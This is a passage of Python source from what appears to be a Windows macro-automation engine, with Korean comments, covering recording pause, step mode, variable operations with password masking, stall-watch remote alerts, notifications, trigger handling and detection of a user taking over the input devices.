            self.update_status(
                f"⏸ 녹화를 잠시 정지했습니다. 지금 하는 동작은 기록되지 않습니다. (현재 {n}개) — Pause로 재개"
                if paused else
                f"🔴 녹화를 다시 시작했습니다. ({n}개 캡처됨)")
        # 창은 녹화 동안 내려가 있어 화면 위 안내문만 보인다 - 멈춘 동안 '녹화 중'이 그대로면 멈춘 줄 모른다(2026-11-26).
        overlay = getattr(self, "_recording_overlay", None)
        if overlay is not None and not capture:
            try:
                overlay.set_prompt(self.RECORDING_PAUSED_PROMPT if paused else self.RECORDING_PROMPT)
            except Exception as e:
                self._log_and_notify("녹화 안내문 변경 실패", e)
        return True

    def toggle_pause(self):
        """Pause 키/버튼 한 방에 일시중지↔재개.

        녹화 중이면 매크로가 아니라 **녹화** 일시정지를 토글한다 - 그때는 매크로가 돌고 있을 수
        없으므로(start_macro의 is_recording 가드) 키 하나로 두 상태를 겸해도 충돌하지 않는다."""
        if getattr(self, "is_recording", False):
            return self.toggle_recording_pause()
        if not self.is_running:
            return False
        return self.resume_macro() if self.is_paused else self.pause_macro()

    def _await_step_gate(self, highlight_xy=None, highlight_label=None):
        """Blocks before one cycle step until the user advances (step_next), step mode is turned
        off mid-run, or the macro stops. Gated per cycle STEP, never per condition-poll tick: a
        trigger polls its condition many times a second, so gating every tick would make "wait
        until this appears" impossible to step through - one whole trigger-wait is one step here,
        matching how _dry_run_check_trigger already treats a trigger as a single unit.

        Uses Event.wait (not time.sleep polling like _dry_run_ask_condition) so step_next wakes it
        instantly rather than up to a tick late; the timeout only exists so is_running/step_mode
        changes are still noticed while nothing sets the gate."""
        self.step_gate.clear()
        self.execution_status["step_paused"] = True
        if self.execution_status_callback:
            try:
                self.execution_status_callback(self.execution_status)
            except Exception as e:
                self._log_and_notify("단계 일시정지 상태 전송 실패", e, once_key="step_status")
        if highlight_xy and self.step_highlight_callback:
            try:
                self.step_highlight_callback(highlight_xy[0], highlight_xy[1], highlight_label or "")
            except Exception as e:
                self._log_and_notify("단계 하이라이트 표시 실패", e, once_key="step_highlight")

        waited_from = self._now()
        while self.is_running and self.step_mode and not self.step_gate.is_set():
            self.step_gate.wait(timeout=0.1)
        self._stall_waited += self._now() - waited_from
        self.step_gate.clear()

        self.execution_status["step_paused"] = False
        if self.step_hide_highlight_callback:
            try:
                self.step_hide_highlight_callback()
            except Exception as e:
                self._log_and_notify("단계 하이라이트 제거 실패", e, once_key="step_highlight_hide")

    def _background_watch_names(self):
        """Condition names (or a fallback label) for every active background/reflex trigger -
        so the overlay can show "watching for X" instead of giving no indication at all that a
        background monitor thread is running."""
        names = []
        for monitor in self._background_monitors_for_runtime():
            idx = self._reference_index(
                monitor.get("cond_index"), len(self.conditions))
            cond = self.conditions[idx] if idx is not None else None
            if cond is not None:
                names.append(cond.get("name") or f"조건 {idx + 1}")
            else:
                names.append("조건")
        return names

    def _condition_name_at(self, index):
        """조건 번호로 이름 하나. 없으면 "조건 N"으로 부른다(안내문에만 쓴다)."""
        conditions = getattr(self, "conditions", []) or []
        if isinstance(index, int) and 0 <= index < len(conditions):
            name = (conditions[index] or {}).get("name")
            if name:
                return str(name)
            return f"조건 {index + 1}"
        return "이름 없는 감시"

    def _background_monitors_for_runtime(self):
        """Return derived monitors during a run, persisted legacy data otherwise."""
        active = getattr(self, "_active_global_monitors", None)
        if self.is_running and active is not None:
            return active
        return getattr(self, "global_monitors", [])

    def _execute_trigger_target(self, cfg):
        """Runs the (optional) single cycle/action a trigger config points at when its condition fires."""
        t_type = cfg.get("target_type", "cycle")
        if t_type == "cycle":
            raw_idx = cfg.get("target_index", 0)
            t_idx = self._reference_index(raw_idx, len(self.cycles))
            if t_idx is not None:
                self._execute_cycle_logic(t_idx)
            else:
                self._warn_step(
                    "트리거의 대상 사이클 번호가 잘못됐습니다",
                    ValueError(str(raw_idx)),
                    once_key=f"trigger_badtarget_{raw_idx}")
        elif t_type == "action":
            aid = cfg.get("action_id")
            if aid and aid in self.actions:
                # 재시도 설정은 액션 자체에 붙어 있다. 어디서 실행되든 같게 동작해야
                # 사용자가 "여기서는 왜 재시도를 안 하지"로 혼란스럽지 않다.
                self._run_action_with_retry(self.actions[aid])
        # t_type == "none": no target execution

    def _apply_var_edit(self, cfg):
        var_name = cfg.get("var_edit_name", "")
        if not var_name:
            return
        var_op = cfg.get("var_edit_operator", "=")

        # 📝 글자 담기. 숫자 연산과 **완전히 분리된 길**이다 - 기존 연산자(=, +, -, *, /, %,
        # expr)는 예전과 한 글자도 다르게 동작하지 않는다. 화면에서 읽은 글자나 클립보드처럼
        # 숫자가 아닌 값은 이 길로만 들어온다.
        if var_op == "settext":
            text = cfg.get("var_edit_text")
            if text is None:
                text = cfg.get("var_edit_value", "")
            # 숫자 쪽(expr)이 `${변수}`를 이미 쓰고 있으므로 글자 쪽도 같아야 한다.
            # 한쪽만 되면 사용자는 어느 칸에서 되는지를 외워야 한다.
            if self._refuses_secret_into_variable(
                    text, var_name=var_name, label=var_name,
                    once_key=f"settext_secret:{var_name}"):
                return
            self.variables[var_name] = self._expand_placeholders(
                text, label=var_name, allow_secrets=False)
            self._remember_dry_run_variable_output(var_name)
            self._mark_variable_changed(var_name)
            if self.dry_run:
                self._emit_dry_run(
                    "log", f"📝 변수 변경: {var_name} := \"{self.variables[var_name]}\"")
            return

        current_raw = self.variables.get(var_name, 0.0)
        if isinstance(current_raw, str):
            # 글자가 든 변수에 숫자 연산을 걸었다. 예전에는 여기서 ValueError가 나며 매크로가
            # 통째로 죽었다(VariableExpressionError가 아니라 아래 except가 못 잡는다).
            self._step_failed(cfg, 
                f"변수 '{var_name}'에는 텍스트(\"{current_raw}\")가 들어 있어 숫자 연산을 할 수 없습니다",
                VariableExpressionError(f"{var_op}"), once_key=f"var_text_math:{var_name}")
            if self.dry_run:
                self._emit_dry_run(
                    "log", f"⚠️ 변수 계산 실패: {var_name} — 텍스트에는 숫자 연산을 할 수 없습니다")
            return
        current_val = float(current_raw)
        expression = str(cfg.get("var_edit_expression") or "").strip()
        if expression and var_op not in ("expr", "="):
            # **수식이 연산자를 이긴다.** 아래 조건이 `var_op == "expr" or expression`이라,
            # 수식 칸에 글자가 남아 있기만 하면 고른 연산자는 무시된다. "+1"을 시켰는데
            # 예전 수식이 도는 셈이라 값이 조용히 엉뚱해진다.
            #
            # 화면과 .ams는 둘을 동시에 못 만든다(모드를 바꾸면 수식 칸을 지우고, 파서는
            # var_expr= 아니면 var_op=/var_val= 둘 중 하나만 받는다). 그런데 **API는
            # 둘 다 받는다** - AI 에이전트가 쓰는 길이다. 그쪽에서 앞선 수식을 안 지우고
            # 연산자만 바꾸면 여기로 들어온다.
            #
            # 어느 쪽이 맞는지는 알 수 없으니 예전처럼 수식을 쓰되, 말은 한다. "="는
            # 기본값이라 옛 저장 파일에서 그냥 붙어 있는 경우가 많아 뺀다.
            self._warn_step(
                f"변수 '{var_name}'에 수식과 연산자 '{var_op}'가 함께 있어 수식을 사용합니다"
                f" (연산자를 사용하려면 수식 입력란을 비우세요): {expression}",
                VariableExpressionError(f"{var_op} vs {expression}"),
                once_key=f"var_op_vs_expr:{var_name}")

        try:
            if var_op == "expr" or expression:
                if not expression:
                    raise VariableExpressionError("수식이 비어 있습니다.")
                new_val = evaluate_variable_expression(
                    expression, self._expression_names(), current_value=current_val)
                display_operation = f":= {expression}"
            else:
                try:
                    var_val = float(cfg.get("var_edit_value", 0))
                except (TypeError, ValueError) as exc:
                    raise VariableExpressionError("변수에 적용할 값이 숫자가 아닙니다.") from exc
                if var_op == "+": new_val = current_val + var_val
                elif var_op == "-": new_val = current_val - var_val
                elif var_op == "*": new_val = current_val * var_val
                elif var_op == "/":
                    if var_val == 0:
                        raise VariableExpressionError("0으로 나눌 수 없습니다.")
                    new_val = current_val / var_val
                elif var_op == "%":
                    if var_val == 0:
                        raise VariableExpressionError("0으로 나눈 나머지를 구할 수 없습니다.")
                    new_val = current_val % var_val
                elif var_op == "=": new_val = var_val
                else:
                    raise VariableExpressionError(f"지원하지 않는 변수 연산자입니다: {var_op}")
                if not math.isfinite(float(new_val)):
                    raise VariableExpressionError("변수 연산 결과는 유한한 숫자여야 합니다.")
                display_operation = f"{var_op} {var_val}"
        except VariableExpressionError as exc:
            # A bad shared macro must not silently turn a useful value into zero. Leave the target
            # untouched and surface the exact expression error in both normal and rehearsal runs.
            self._step_failed(cfg, f"변수 '{var_name}' 계산 실패", exc)
            if self.dry_run:
                self._emit_dry_run("log", f"⚠️ 변수 계산 실패: {var_name} — {exc}")
            return

        self.variables[var_name] = float(new_val)
        self._remember_dry_run_variable_output(var_name)

        self._mark_variable_changed(var_name)

        if self.dry_run:
            self._emit_dry_run(
                "log", f"🔢 변수 변경: {var_name} {display_operation} → {self.variables[var_name]}")

    def _mark_variable_changed(self, var_name):
        """변수가 실제로 다른 값이 됐을 때 시각을 남긴다. 정체 감시가 폴링으로 값을 비교해서
        알아내면 안 되는 이유: 폴링 두 틱 사이에 A→B→A로 돌아온 값은 "안 변했다"로 보이는데
        실제로는 매크로가 멀쩡히 돌고 있는 것이다. 그래서 바뀌는 지점에서 직접 찍는다.

        **변수를 바꾸는 길은 열일곱 군데가 넘는다** - 변수 조작, 변수에 값 저장, 글자 편집,
        파일/명령 결과, 프로그램 확인, 목록 반복, AI 판단, 그리고 변수 탭의 수동 수정
        (backend/server.py). 전부 이 함수를 불러야 한다. 한 곳만 빠뜨리면 그 길로만
        움직이는 매크로가 "멈췄다"로 보여 헛알람이 나간다 - 실제로 AI 판단 경로가
        그랬다. 빠진 곳이 생기지 않게 시험(test_variable_change_marked)이 지킨다.

        예외가 하나 있다: 리허설이 끝나고 원래 값으로 되돌리는 _restore_dry_run_variables.
        되돌리기는 매크로가 일한 것이 아니므로 "움직였다"로 세면 안 된다."""
        new_val = self.variables.get(var_name)
        if isinstance(new_val, str):
            masked = self._mask_known_secrets(new_val)
            if masked != new_val:
                # 변수는 💾 매크로 파일·자동 저장·멈춘 자리·화면의 변수 칸으로 나간다 - 비밀번호를 담아 두지 않는다(라운드 13).
                self.variables[var_name] = new_val = masked
                if self.update_status and var_name not in self.__dict__.setdefault("_masked_vars_noted", set()):
                    self._masked_vars_noted.add(var_name)
                    self.update_status(f"🔐 변수 '{var_name}'에 비밀번호가 저장되지 않도록 ●●●●로 가렸습니다"
                                       " (비밀번호가 필요하면 입력할 위치에 ${비밀:이름}을 그대로 사용하세요)")
        prev = self._var_last_changed.get(var_name)
        if prev is None or prev[0] != new_val:
            now = self._stall_now()
            self._var_last_changed[var_name] = (new_val, now)
            before = prev[0] if prev is not None else self.__dict__.get("_var_start_values", {}).get(var_name)
            moved = self.__dict__.setdefault("_var_last_moved", {}).setdefault(var_name, {})
            for way in self._stall_ways(before, new_val):
                moved[way] = now

    _stall_waited = 0.0

    def _stall_now(self):
        """정체 감시의 시계. 일시정지한 시간(_now)과 사람·AI의 답이나 단계별 실행의 다음 버튼을 기다린 시간은 뺀다 -
        그동안은 변수가 바뀔 수 없는데, 예전엔 재개하자마자 '안 바뀌었다'고 알렸다."""
        return self._now() - self._stall_waited

    # 정체 감시 방향: any = 줄거나 오르지 않으면, down = 줄지 않으면, up = 오르지 않으면
    @staticmethod
    def _stall_ways(before, after):
        """이 변화가 오른 것인가 준 것인가. 숫자로 견줄 수 없으면(글자·목록·처음 생긴 값) 둘 다로 본다 -
        방향을 모르는 변화를 '안 움직였다'로 세면 멀쩡히 도는 매크로에 헛알람이 나간다."""
        def number(value):
            if isinstance(value, str):
                value = value.replace(",", "").strip()
            try:
                return float(value)
            except (TypeError, ValueError):
                return None
        a, b = number(before), number(after)
        if a is None or b is None or not (a < b or a > b):
            return ("up", "down")
        return ("up",) if b > a else ("down",)

    def _check_variable_stall(self):
        """_check_global_duration에 얹혀 도는 주기 검사 (별도 스레드를 띄우지 않는다).
        호출 자체는 매 ~10ms마다 들어오므로 실제 검사 본문은 초당 1회로 제한한다."""
        # 리허설은 실제 알림을 보내지 않는다 (_fire_trigger_alert와 같은 원칙). 리허설 중에도
        # _check_global_duration은 돌기 때문에 이 가드가 없으면 검증만 해보려던 사용자에게
        # 진짜 Discord/Telegram 메시지가 날아간다.
        if self.dry_run:
            return
        now_mono = self._stall_now()
        if now_mono - self._stall_last_check_mono < 1.0:
            return
        self._stall_last_check_mono = now_mono

        if not self.notify_config_callback or not self.notify_alert_callback:
            return
        try:
            cfg = self.notify_config_callback()
        except Exception:
            return
        watch = (cfg or {}).get("stall_watch") or {}
        if not watch.get("enabled"):
            return
        var_name = watch.get("var_name", "")
        if var_name not in self.variables:
            return  # 오타났거나 지워진 변수 - 조용히 넘어간다

        # 실행 시작 이후 한 번도 안 바뀐 경우를 기준 없음으로 보고 넘기면 안 된다. 매크로가
        # 처음부터 막혀 있으면 변수가 아예 안 움직이는데, 그게 바로 가장 알고 싶은 상황이다.
        # 그래서 변화 기록이 없으면 실행 시작 시각을 기준으로 삼는다.
        last_seen = self._var_last_changed.get(var_name)
        last_change_mono = last_seen[1] if last_seen else self._stall_watch_start_mono
        way = watch.get("direction")
        if way not in ("up", "down"):
            way = "any"      # 방향을 고르기 전에 저장한 설정도 예전처럼 동작한다
        else:
            last_change_mono = self._var_last_moved.get(var_name, {}).get(way, self._stall_watch_start_mono)

        try:
            timeout_min = float(watch.get("timeout_minutes", 30))
        except (TypeError, ValueError):
            return
        if timeout_min <= 0:
            return

        # 같은 정체인지는 '어느 변수가 언제부터'로 가린다. 예전엔 **다른** 변수가 바뀌어도 다시 알릴 수 있게 풀려서,
        # 반복 횟수를 세는 변수가 함께 있으면 같은 알림이 되풀이해서 나갔다(2026-12-31).
        stalled = (var_name, way, last_change_mono)
        if (now_mono - last_change_mono) / 60.0 >= timeout_min and self._stall_alert_fired != stalled:
            self._stall_alert_fired = stalled  # 콜백보다 먼저 세워야 중복 발사를 막는다
            now_value = self.variables.get(var_name)
            self._send_remote_alert({
                "any": f"⚠️ 변수 '{var_name}' 값이 {timeout_min:g}분 동안 줄거나 오르지 않았습니다 (현재 값: {now_value}). 매크로가 정지했을 수 있습니다.",
                "down": f"⚠️ 변수 '{var_name}' 값이 {timeout_min:g}분 동안 줄지 않았습니다 (현재 값: {now_value}). 매크로가 정지했을 수 있습니다.",
                "up": f"⚠️ 변수 '{var_name}' 값이 {timeout_min:g}분 동안 오르지 않았습니다 (현재 값: {now_value}). 매크로가 정지했을 수 있습니다.",
            }[way])

    def _send_remote_alert(self, message, include_screenshot=None, user_text=False):
        """알림 발사 단일 창구. 콜백 너머(backend/server.py)에서 전송은 데몬 스레드로 나가므로
        여기서 실행 스레드가 붙잡히지 않는다.

        include_screenshot이 None이면 사용자의 알림 설정을 그대로 따른다. 🔔 알림 액션만
        이 값을 넘겨 액션 하나에 대해서만 다르게 정한다 - "완료됐다"는 화면이 필요 없고
        "여기서 막혔다"는 화면이 있어야 하는데, 그 판단은 액션마다 다르다.

        user_text=True면 사용자가 쓴 문구(🔔 알림 액션)다 - 영어 화면에서도 옮기지 않는다(backend/native_text.py).
        엔진이 만든 알림(트리거 발동·변수 정체)은 받는 쪽이 화면 언어로 옮긴다."""
        if not self.notify_alert_callback:
            return
        try:
            if include_screenshot is None and not user_text:
                self.notify_alert_callback(message)
            else:
                # 옛 콜백(인자를 덜 받는 것)과도 동작해야 한다 - 시험과 CLI가 그렇다. 받는 만큼만 넘긴다.
                calls = [lambda: self.notify_alert_callback(message, include_screenshot),
                         lambda: self.notify_alert_callback(message)]
                if user_text:
                    calls.insert(0, lambda: self.notify_alert_callback(message, include_screenshot, user_text=True))
                for i, call in enumerate(calls):
                    try:
                        call()
                        break
                    except TypeError:
                        if i == len(calls) - 1:
                            raise
        except Exception as e:
            self._warn_step("원격 알림 전송 실패 (매크로는 계속 실행됨)", e)

    # ── 🔔 알림 전송 ────────────────────────────────────────────────
    #
    # 알림 자체는 처음부터 있었지만 **보내는 시점을 시스템이 정했다** - 트리거가 발동할 때,
    # 변수가 오래 안 변할 때, 실패 요약. "내가 원하는 지점에서 내가 쓴 문구로"가 없어서,
    # 두 시간짜리 자동화가 끝났는지 알려면 화면을 봐야 했다.
    def _notify_action(self, action):
        label = action.get("name") or "알림 전송"
        message = self._expand_placeholders(action.get("message") or "", label=label)
        if not message.strip():
            self._step_failed(action, f"'{label}': 전송할 문구가 비어 있습니다",
                                 ValueError("message"), once_key=f"notify_empty:{label}")
            return

        # 화면 로그에는 언제나 남긴다. 원격 채널을 안 켠 사용자에게도 이 액션이
        # 아무 일도 안 하는 것처럼 보이면 안 된다.
        if self.update_status:
            self.update_status(f"🔔 {message}")

        if action.get("sound"):
            try:
                # 이미 선언해 둔 user32.MessageBeep을 쓴다(새 의존성 없음).
                # 0xFFFFFFFF = 기본 시스템 삑 소리.
                ctypes.windll.user32.MessageBeep(0xFFFFFFFF)
            except Exception as exc:
                self._warn_step(f"'{label}': 소리를 내지 못했습니다", exc,
                                     once_key=f"notify_beep:{label}")

        if action.get("desktop"):
            self._show_desktop_notification(label, message)

        if action.get("remote", True):
            self._send_remote_alert(message, include_screenshot=bool(action.get("screenshot")), user_text=True)

    def _show_desktop_notification(self, label, message):
        """💻 이 PC 화면 오른쪽 아래에 Windows 알림을 띄운다(2026-11-22 r9a: 알림이 휴대폰뿐이었다).
        못 띄워도 매크로는 계속 간다 - 문구는 이미 실행 로그에 남았다. 못 띄운 까닭은 한 번만 말한다."""
        callback = self.desktop_notify_callback
        shown = False
        error = None
        if callback is not None:
            try:
                shown = bool(callback(label, message))
            except Exception as exc:
                error = exc
        if not shown:
            self._warn_step(f"'{label}': PC 화면 알림을 표시하지 못했습니다(문구는 실행 로그에 남았습니다)",
                            error or RuntimeError("desktop notification unavailable"),
                            once_key=f"notify_desktop:{label}")

    def _fire_trigger_alert(self, trigger_cfg, cond=None, cond_index=None):
        """3개 트리거 발동 지점(_check_and_handle_trigger / _execute_trigger_block /
        _execute_sequence_trigger)이 공유하는 알림 발사. trigger_cfg는 각 지점이 이미 들고 있는
        설정 딕셔너리다 - 백그라운드 모니터는 조건 자체가 아니라 모니터 딕셔너리를 넘기므로
        조건 이름은 cond_index로 따로 찾아야 한다."""
        if self.dry_run or not trigger_cfg.get("remote_alert_on_trigger"):
            return
        if cond is None:
            cond_index = self._reference_index(cond_index, len(self.conditions))
            if cond_index is not None:
                cond = self.conditions[cond_index]
        self._send_remote_alert(f"🚨 트리거 발동: {(cond or {}).get('name') or '조건'}")

    def _execute_sequence_tasks(self, tasks):
        """Runs a user-defined chain of {target_type, target_id, loop_mode, loop_val} tasks in order."""
        for task in tasks:
            if not self.is_running: break
            t_type = task.get("target_type")
            t_id = task.get("target_id")
            mode = task.get("loop_mode", "count")
            if mode not in ("count", "duration"):
                # With neither of the two checks below active, the while-loop has no exit
                # condition and repeats the task until the user stops the whole macro.
                self._warn_step(
                    "시퀀스 작업의 반복 방식이 잘못됐습니다",
                    ValueError(str(mode)), once_key=f"seqtask_badmode_{mode}")
                continue
            raw_val = task.get("loop_val", 1)
            try:
                val = float(raw_val)
            except (TypeError, ValueError):
                val = math.nan
            if not math.isfinite(val) or val <= 0:
                self._warn_step(
                    "시퀀스 작업의 반복 값이 잘못됐습니다",
                    ValueError(str(raw_val)),
                    once_key=f"seqtask_badval_{mode}_{raw_val}")
                continue
            if mode == "duration":
                val = val * unit_to_seconds_multiplier(task.get("loop_val_unit", "s"))

            target_cycle_index = None
            if t_type == "cycle":
                try:
                    target_cycle_index = int(t_id)
                except (TypeError, ValueError, OverflowError):
                    target_cycle_index = -1
                if not 0 <= target_cycle_index < len(self.cycles):
                    self._warn_step(
                        "시퀀스 작업의 사이클 번호가 잘못됐습니다",
                        ValueError(str(t_id)), once_key=f"seqtask_badidx_{t_id}")
                    continue
            elif t_type == "action":
                if not isinstance(t_id, str) or t_id not in self.actions:
                    self._warn_step(
                        "시퀀스 작업의 액션을 찾을 수 없습니다",
                        ValueError(str(t_id)), once_key=f"seqtask_badaction_{t_id}")
                    continue
            else:
                self._warn_step(
                    "시퀀스 작업의 대상 종류가 잘못됐습니다",
                    ValueError(str(t_type)), once_key=f"seqtask_badtarget_{t_type}")
                continue

            start_t = self._now()
            run_count = 0
            while self.is_running:
                if mode == "count":
                    if run_count >= val: break
                elif mode == "duration":
                    if self._now() - start_t >= val: break

                if t_type == "cycle":
                    # 예전에는 이 호출 전체가 `except: pass`로 감싸여 있었다. 두 가지가 조용히
                    # 사라졌다:
                    #
                    #  ① **엔진의 제어 신호**. RestartException/ChangeOrderException/
                    #     CycleBreakException은 전부 Exception 하위라, 여기서 잡히면
                    #     "재시작"·"사이클 순서 변경"으로 설정한 트리거가 아무 일도 안 하게
                    #     된다. 같은 일을 하는 _execute_trigger_target은 안 감싸고 있어서
                    #     "특정 사이클 실행"으로는 되는데 "시퀀스 실행"으로는 안 되는,
                    #     설명할 수 없는 차이가 났다.
                    #  ② **진짜 오류**. 사이클 안에서 무엇이 터지든 그대로 넘어가고,
                    #     count 모드면 남은 횟수만큼 계속 헛돈다.
                    #
                    # 그래서 제어 신호는 그대로 올려보내고(위에서 처리한다), 진짜 오류만
                    # 잡아서 알린 뒤 다음 작업으로 넘어간다.
                    try:
                        self._execute_cycle_logic(target_cycle_index)
                    except MacroTriggerException:
                        raise      # 제어 신호 - 메인 루프가 받아야 한다
                    except Exception as e:
                        self._warn_step(
                            f"시퀀스 작업의 사이클 '{self.cycles[target_cycle_index].get('name', target_cycle_index)}' 실행 실패", e,
                            once_key=f"seqtask_cycle_{target_cycle_index}")
                elif t_type == "action":
                    self._run_action_with_retry(self.actions[t_id])
                run_count += 1

    @contextmanager
    def _replaying_recorded_keys(self):
        """앞 창에 녹화를 재생하는 구간. 이 녹화가 누른 Ctrl·Shift를 뗄 때까지 트리거를 미룬다(_check_and_handle_trigger).
        구간이 끝나면 뗌이 없는 녹화라도 더 미루지 않는다."""
        outer = self._keys_before_replay, self._replay_ime_fixed
        self._keys_before_replay, self._replay_ime_fixed = set(self._held_keys), False
        try:
            yield
        finally:
            self._keys_before_replay, self._replay_ime_fixed = outer

    def _check_and_handle_trigger(self):
        """백그라운드 감시가 넘긴 트리거를 처리한다. 처리했으면 True. 마우스 버튼을 누른 동안은 미룬다.
        녹화 재생이 Ctrl·Shift 같은 조합 키를 누른 동안에도 입력을 보내는 트리거는 미룬다(그 클릭·글자가 Ctrl 조합이 된다).
        오래 누르는 녹화면 늦지 않게 1초만 기다리고, Ctrl·Shift를 뗐다가 처리한 뒤 다시 누른다. 정지처럼 입력이 없는 것은 바로 한다."""
        if getattr(self, '_is_handling_trigger', False):
            return False
        if getattr(self, "_held_buttons", None):
            return False
        cond = self.triggered_condition
        if not cond:
            self._trigger_deferred_at = None
            return False
        before = getattr(self, "_keys_before_replay", None)
        lifted = []
        if before is not None and (cond.get("target_type", "cycle") != "none" or cond.get("after_trigger") == "sequence"):
            combos = [key for key in self._held_keys - before if _bare_key_name(key) in _COMBO_KEYS]
            if combos:
                if getattr(self, "_trigger_deferred_at", None) is None:
                    self._trigger_deferred_at = self._now()
                if self._now() - self._trigger_deferred_at < 1.0:
                    return False
                # Alt·Windows는 그것만 떼면 메뉴·시작 화면이 열린다 - 누른 채 둔다.
                lifted = [key for key in combos if _bare_key_name(key) in ("ctrl", "shift")]
        self._trigger_deferred_at = None

        self._is_handling_trigger = True
        try:
            self.triggered_condition = None
            for key in lifted:
                self._release_replay_key(key)
            # 녹화의 한/영은 첫 키에서 한 번만 맞춘다. 트리거가 바꿔 놓으면 남은 글자가 틀리므로 되돌린다.
            hwnd = window_utils.foreground_window() if getattr(self, "_replay_ime_fixed", False) else None
            ime = window_utils.ime_hangul(hwnd) if hwnd else None

            # cond는 조건이 아니라 모니터 딕셔너리다 (after_trigger 등 트리거 설정을 담고
            # 있어서 그대로 넘어온다) - 알림에 쓸 조건 이름은 cond_index로 찾아야 한다.
            self._fire_trigger_alert(cond, cond_index=cond.get("cond_index"))

            self._execute_trigger_target(cond)

            # Handle After Trigger - shared with cycle-internal trigger blocks and global
            # sequence checkpoints via _apply_trigger_directive (ROADMAP.md P1-1).
            self._apply_trigger_directive(cond, cond.get("after_trigger", "resume"))
            if (self.is_running and ime is not None and window_utils.foreground_window() == hwnd
                    and window_utils.ime_hangul(hwnd) == (not ime)):
                self._switch_ime(hwnd, ime)
            if self.is_running:
                for key in lifted:
                    self._press_replay_key(key)
        finally:
            self._is_handling_trigger = False
        return True

    def _execute_sequence_trigger(self, item):
        """
        Foreground (blocking) trigger checkpoint inside the global execution sequence.
        Polls until the condition fires or times out, then applies the configured
        after_trigger/not_detected_action directive via _apply_trigger_directive(). Control-flow
        directives (stop/restart/change_order) raise and propagate straight up through
        _macro_loop's existing exception handlers; anything else just returns.
        """
        raw_idx = item.get("condition_index")
        c_idx = self._reference_index(raw_idx, len(self.conditions))
        if c_idx is None:
            self._warn_step(
                "전체 실행 트리거의 조건 번호가 잘못됐습니다",
                ValueError(str(raw_idx)),
                once_key=f"sequence_trigger_badcondition_{raw_idx}")
            return

        cond = self.conditions[c_idx]

        if self.dry_run:
            self._dry_run_check_trigger(cond, item, has_target=True)
            return

        timeout = self._trigger_timeout_seconds(
            item,
            "전체 실행 트리거의 시간 제한이 잘못됐습니다",
            f"sequence_trigger_badtimeout_{c_idx}")
        if timeout is None:
            return
        if cond.get("cond_type") == "agent":
            self._execute_agent_checkpoint_trigger(
                cond, item, has_target=True, timeout=timeout)
            return
        trigger_mode = item.get("trigger_mode") or cond.get("trigger_mode", "always")
        start_time = self._now()
        prev_detected = False

        with self._timer_resolution_for_wait() as boost:
            while self.is_running:
                self._check_global_duration()

                needs_screenshot = cond.get("cond_type", "image") in ["image", "text"]
                needs_ocr_full = condition_needs_full_ocr(cond)
                screenshot_pil, screen_text_full, screen_origin = self._capture_for_conditions(
                    needs_screenshot, needs_ocr_full)

                is_detected = self._evaluate_single_condition(cond, screenshot_pil, screen_text_full, screen_origin)

                should_trigger = False
                if trigger_mode == "always" and is_detected:
                    should_trigger = True
                elif trigger_mode == "appear" and is_detected and not prev_detected:
                    should_trigger = True
                elif trigger_mode == "disappear" and not is_detected and prev_detected:
                    should_trigger = True
                prev_detected = is_detected

                if should_trigger:
                    # 알림은 지시(_apply_trigger_directive)보다 먼저 - stop/restart 계열은 예외를
                    # 던지고 나가므로 뒤에 두면 그 경우에만 알림이 빠진다.
                    self._fire_trigger_alert(item, cond=cond)
                    self._execute_trigger_target(item)
                    # Raises for stop/restart/change_order; returns normally for resume/variable_edit/
                    # a resumed sequence - see _apply_trigger_directive (shared with cycle-internal
                    # trigger blocks, ROADMAP.md P1-1).
                    self._apply_trigger_directive(item, item.get("after_trigger", "resume"))
                    return

                if timeout > 0 and (self._now() - start_time) >= timeout:
                    # NOTE: unlike cycle-internal trigger blocks, global sequence triggers share a
                    # single sequence_tasks/after_sequence pair between the detected and not-detected
                    # branches (no nd_sequence_tasks equivalent here) - preserved as-is.
                    self._apply_timeout_directive(cond, item, trigger_mode, timeout)
                    return

                self._wait_poll_sleep(cond, boost, start_time + timeout if timeout > 0 else None)

    def _pointer_now(self):
        try:
            x, y = pyautogui.position()
            return (int(x), int(y))
        except Exception:
            return None

    # 키보드·클릭(마우스를 안 움직인 입력)은 이만큼 지난 뒤에야 '잡음'으로 본다 - 그사이 Pause로 일시정지했거나
    # F10으로 멈췄다면 그 키는 Ornel에게 한 말이지 일을 넘겨받은 것이 아니다(4차 점검 B6).
    TAKEOVER_KEY_GRACE = 0.5

    def _takeover_anchor(self):
        """사람 손 감시의 기준: [커서 x, y, 마지막 입력 시각(Windows), 키 입력을 처음 본 때, 마지막으로 본 커서]. 꺼져 있으면 None."""
        if not getattr(self, "stop_on_user_input", False):
            return None
        pointer = self._pointer_now()
        if not pointer:
            return None
        return [pointer[0], pointer[1], window_utils.last_input_tick(), None, tuple(pointer), window_utils.keys_held()]

    def _user_took_over(self, anchor):
        """사람이 마우스를 잡았는가. 감시가 꺼져 있거나 판단할 수 없으면 False.

        **왜 훅을 안 쓰나**: 매크로가 pyautogui로 만든 움직임도 OS에는 진짜 입력이라
        마우스 훅에 똑같이 들어온다. 훅으로 들으면 자동화가 자기 움직임을 사람으로
        착각한다. 그래서 훅 대신 **대기하는 동안 커서가 움직였는가**만 본다 -
        대기 중에는 매크로가 커서를 건드리지 않으므로, 그때의 움직임은 사람이다."""
        if not getattr(self, "stop_on_user_input", False) or not anchor:
            return False
        current = self._pointer_now()
        if not current:
            return False
        threshold = max(2, int(getattr(self, "user_takeover_threshold", 12)))
        if abs(current[0] - anchor[0]) > threshold or abs(current[1] - anchor[1]) > threshold:
            return True
        # ⌨ 키보드·클릭·휠: 커서는 그대로인데 Windows의 '마지막 입력'이 바뀌었다(대기 중엔 매크로가 아무것도 안 보낸다).
        # 커서가 조금이라도 움직였으면(손떨림) 그 입력은 마우스라 위의 기준에 맡기고 키 기준만 지금으로 옮긴다.
        if len(anchor) < 5:
            return False
        tick = window_utils.last_input_tick()
        now = time.monotonic()
        if (tuple(current) != tuple(anchor[4]) or tick is None or anchor[2] is None
                or now - getattr(self, "_pause_changed_mono", 0.0) < 1.0):
            # 일시정지·이어 하기 직후 1초는 그 Pause 키를 떼는 입력이다 - 사람이 일을 넘겨받은 것이 아니다.
            anchor[2], anchor[3], anchor[4] = tick, None, tuple(current)
            return False
        if tick == anchor[2]:
            return False
        if len(anchor) > 5 and anchor[5]:
            # 기다리기 전부터 누르고 있던 키를 뗀 것이다(▶을 건 F9 등) - 사람이 일을 넘겨받은 게 아니다(5차 점검 C1).
            anchor[5] = anchor[5] & window_utils.keys_held()
            anchor[2], anchor[3] = tick, None
            return False
        if anchor[3] is None:
            anchor[3] = now
            return False
        if now - anchor[3] < self.TAKEOVER_KEY_GRACE:
            return False
